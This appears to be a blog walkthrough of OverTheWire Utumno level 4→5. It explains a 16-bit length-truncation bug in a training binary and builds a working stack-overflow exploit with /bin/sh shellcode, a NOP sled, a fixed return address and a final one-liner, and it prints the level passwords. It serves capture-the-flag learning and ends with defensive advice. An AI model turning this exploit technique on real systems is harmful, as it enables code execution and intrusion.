---
title: "OverTheWire Utumno — Level 4 → 5"
description: "A step by step tutorial for OverTheWire Utumno Level 4 → 5."
pubDate: "2025-01-11"
slug: "overTheWire-Utumno-Level-4-to-5"
category: "Reverse Engineering"
series: "utumno"
seriesOrder: 5
difficulty: "Advanced"
tags: ["overthewire", "reverse-engineering", "pwn", "memory-corruption", "shellcode", "gdb", "ssh"]
officialUrl: "https://overthewire.org/wargames/utumno/utumno5.html"
comments: true
readingTime: 6
---

## Login

Use the password from **Level 3 → 4**:

```bash
ssh utumno4@utumno.labs.overthewire.org -p 2227
# password: oogieleoga
```

Then move to the game folder:

```bash
cd /utumno
```

---

## Task

Binary: **`/utumno/utumno4`**

* When run **without arguments**, it segfaults immediately.
* With arguments, it:

  1. Parses the **first argument with `atoi`** (size),
  2. Copies **that many bytes** from the **second argument** into a **huge stack buffer** via `memcpy`.
* There’s also a **16-bit check** against the lower half of the parsed size (`AX`) to ensure it’s ≤ 63—easy to bypass.

Goal: overflow the stack to **control EIP**, then **return into our shellcode** placed inside the copied buffer.

---

## Under the Hood: 16-Bit Integer Truncation & Stack Frame Layout

`/utumno/utumno4` demonstrates a classic **integer truncation bug (CWE-197)**: a length variable is checked at one bit width and later consumed at a wider bit width.

Trace the data flow across the two size variables in `main`:

1. **Unchecked 32-bit parse:** `atoi(argv[1])` returns a full 32-bit signed `int` in `EAX`, saved at `[ebp - 0x4]`. (Unlike `strtol`, `atoi` also performs no overflow detection on malformed numeric strings.)
2. **Narrowing to 16 bits:** `mov [ebp - 0x6], ax` copies only the low 16 bits (`[15:0]`) into a `uint16_t` local variable, silently discarding bits `[31:16]`.
3. **Unsigned 16-bit guard:** `cmp word [ebp - 0x6], 0x3f` followed by `jbe` ("jump if below or equal", an unsigned comparison) checks only whether `(size & 0xffff) <= 63`.
4. **Full 32-bit `memcpy`:** If the guard passes, the program reloads the original 32-bit value from `[ebp - 0x4]` into `EDX` and passes it as `size_t n` to `memcpy`.

```text
  argv[1] = "65536"  -->  [ebp - 0x4] = 0x00010000 (32-bit int passed to memcpy)
                                        ^^^^ ^^^^
                                   upper 16  lower 16 (AX)
                                   ignored   checked: 0x0000 <= 0x3f (PASS!)

  Stack frame (allocated by sub esp, 0xff04):
    [ EBP + 0x04 ]  saved EIP          <-- offset 65282 + 4 = 65286 bytes from dst
    [ EBP + 0x00 ]  saved EBP          <-- 4 bytes
    [ EBP - 0x02 ]  ...alignment...
    [ EBP - 0x04 ]  32-bit size
    [ EBP - 0x06 ]  16-bit truncated size
    [ EBP - 0xff02 ] dst buffer        <-- 0xff02 = 65,282 bytes below EBP
```

That hex offset explains the exact empirical padding: `0xff02` equals `65,282` bytes in decimal, and adding the `4`-byte `saved EBP` gives `65,286` bytes from `dst` right up to `saved EIP`. Passing `65536` satisfies the `AX <= 63` check while copying 250 bytes past the end of `dst`.

---

## Source Code (Disassembly Excerpt)

As a companion static inspection step, running `nm -u /utumno/utumno4` (or `readelf -s /utumno/utumno4 | grep FUNC`) immediately highlights the imported libc calls (`atoi`, `memcpy`, `exit`), and `readelf -l /utumno/utumno4` confirms `GNU_STACK` lacks non-executable protection (`RWE`) on this 32-bit training binary. Note also that `sub esp, 0xff04` drops `ESP` by nearly 64 KB, which is why stack addresses inside `dst` appear around `0xfffed...` rather than `0xffffd...`, and why passing a 65,536-byte argument works comfortably within Linux's per-argument `MAX_ARG_STRLEN` limit (128 KB on 4 KB-page systems).

```asm
0x0804844b <+0>:   push  ebp
0x0804844c <+1>:   mov   ebp,esp
0x0804844e <+3>:   sub   esp,0xff04

0x08048454 <+9>:   mov   eax,[ebp+0xc]
0x08048457 <+12>:  add   eax,0x4
0x0804845a <+15>:  mov   eax,[eax]           ; EAX = ptr to argv[1]
0x0804845c <+17>:  push  eax
0x0804845d <+18>:  call  atoi                ; atoi(argv[1])
0x08048462 <+23>:  add   esp,0x4
0x08048465 <+26>:  mov   [ebp-0x4],eax       ; save parsed size
0x08048468 <+29>:  mov   eax,[ebp-0x4]
0x0804846b <+32>:  mov   [ebp-0x6],ax        ; keep low 16 bits in AX
0x0804846f <+36>:  cmp   word [ebp-0x6],0x3f ; AX <= 63 ?
0x08048474 <+41>:  jbe   0x804847d           ; if yes, continue
0x08048476 <+43>:  push  0x1
0x08048478 <+45>:  call  exit

0x0804847d <+50>:  mov   edx,[ebp-0x4]       ; edx = size (full 32-bit)
0x08048480 <+53>:  mov   eax,[ebp+0xc]
0x08048483 <+56>:  add   eax,0x8
0x08048486 <+59>:  mov   eax,[eax]           ; eax = argv[2]
0x08048488 <+61>:  push  edx                 ; n = size
0x08048489 <+62>:  push  eax                 ; src = argv[2]
0x0804848a <+63>:  lea   eax,[ebp-0xff02]    ; dst = big local buf
0x08048490 <+69>:  push  eax
0x08048491 <+70>:  call  memcpy              ; memcpy(dst, src, n)
0x08048496 <+75>:  add   esp,0xc
0x08048499 <+78>:  mov   eax,0x0
0x0804849e <+83>:  leave
0x0804849f <+84>:  ret
```

**Key idea:** If we choose a **very large size** whose **low 16 bits ≤ 63**, the check passes but `memcpy` still copies the **full large size**, smashing the stack into saved EIP.

---

## Exploitation Steps

### 1) Bypass the AX check and confirm EIP control

Use **65536** (`0x00010000`): `AX = 0x0000` (≤ 63), so the check passes, while `memcpy` attempts to copy 65536 bytes.

```bash
gdb -q ./utumno4
(gdb) run 65536 $(python -c "print 'A' * 65536")
# Program received signal SIGSEGV, 0x41414141  → RIP/EIP = 'AAAA'
```

Find the precise EIP offset by probing:

```bash
(gdb) run 65536 $(python -c "print 'A' * 65286 + 'BBBB' + 'C' * 246")
# Program received signal SIGSEGV, 0x42424242  → correct overwrite point
```

*(In this run, EIP is hit by the 4 B’s after 65286 A’s; your exact offset may vary slightly.)*

---

### 2) Drop shellcode + NOP sled and pick a return

Craft the second argument as:

```
[ NOP sled ] [ shellcode ] [ RET (little endian) ] [ padding ]
```

Example shellcode (`/bin//sh`):

```
\x31\xc9\xf7\xe1\xb0\x0b\x51
\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e
\x89\xe3\xcd\x80
```

Probe the stack to pick an address **inside your sled**:

```bash
(gdb) run 65536 $(python -c "print '\x90' * 65265 + '\x31\xc9\xf7\xe1\xb0\x0b\x51\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\xcd\x80' + 'BBBB' + '\x90' * 246")
(gdb) x/300x $esp-300
# ... lots of 0x90 ...
# sled & shellcode visible around 0xfffed660
```

Here, **`0xfffed660`** sits in the sled, so we’ll use **`\x60\xd6\xfe\xff`** as our RET (little-endian).

---

### 3) Win

Final run:

```bash
./utumno4 65536 $(python -c "print '\x90' * 65257 + '\x31\xc9\xf7\xe1\xb0\x0b\x51\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\xcd\x80' + 8 * '\x90' + '\x60\xd6\xfe\xff' + 'C' * 246")
$ whoami
utumno5
$ cat /etc/utumno_pass/utumno5
woucaejiek
```

---

## Password

From my run:

```
woucaejiek
```

---

## Quick One-liner

```bash
/utumno/utumno4 65536 $(python - <<'PY'
print '\x90'*65257 + \
      '\x31\xc9\xf7\xe1\xb0\x0b\x51\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\xcd\x80' + \
      '\x90'*8 + \
      '\x60\xd6\xfe\xff' + \
      'C'*246
PY
)
```

---

## Troubleshooting

* **AX check keeps failing / exits early?** Use a size whose **low 16 bits ≤ 63**—`65536` works because `AX == 0`.
* **No EIP control?** Adjust the offset near **65286** and confirm with a marker (`'BBBB'`).
* **Shellcode not reached?** Pick a **return address inside your NOP sled** (`gdb x/300x $esp-300`) and ensure it’s in **little-endian**.
* **Crashes before shellcode?** Add a few extra NOPs **after** the shellcode to absorb slight address jitter.
* **Quoting issues in the shell?** Prefer Python heredocs or escape quotes carefully inside the subshell. Notice also that `argv[2]` is passed through `execve()` as a NUL-terminated C string, so the sled and shellcode still cannot contain `0x00` bytes even though `memcpy` itself copies raw bytes.

---

## Defensive Takeaway: Preventing Width-Mismatch Bugs

Truncating a length integer between validation and use creates a classic time-of-check to time-of-use (TOCTOU) style mismatch in type width rather than time. Modern C engineering and OS hardening eliminate this class of bug at multiple layers:

* **Validate the exact type passed to the sink:** Parse lengths with `strtoul()` (checking `errno` and end-pointer), store the result in `size_t`, and compare `if (len > sizeof(buf))` directly on that same `size_t` variable—never on a narrowed `short` or `uint16_t` copy.
* **Compiler diagnostics & `FORTIFY_SOURCE`:** Compiling with `-Wall -Wextra -Wconversion` flags narrowing assignments like `uint16_t s = len;`, while `-D_FORTIFY_SOURCE=2` (with `-O2`) replaces `memcpy` into fixed-size stack arrays with `__memcpy_chk`, aborting at runtime if `n` exceeds `sizeof(buf)`.
* **Stack canaries, NX, and ASLR:** Because `memcpy` overflows linearly across the stack frame, `-fstack-protector-strong` detects the corrupted canary before `ret` executes. Even without a canary, `NX` prevents executing instructions copied onto the stack, and `ASLR` prevents predicting fixed buffer addresses like `0xfffed660`.

---

**Congrats 🎉** You abused a **16-bit size check** to drive a **massive `memcpy` overflow** and returned straight into your sled + shellcode—clean and satisfying!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)
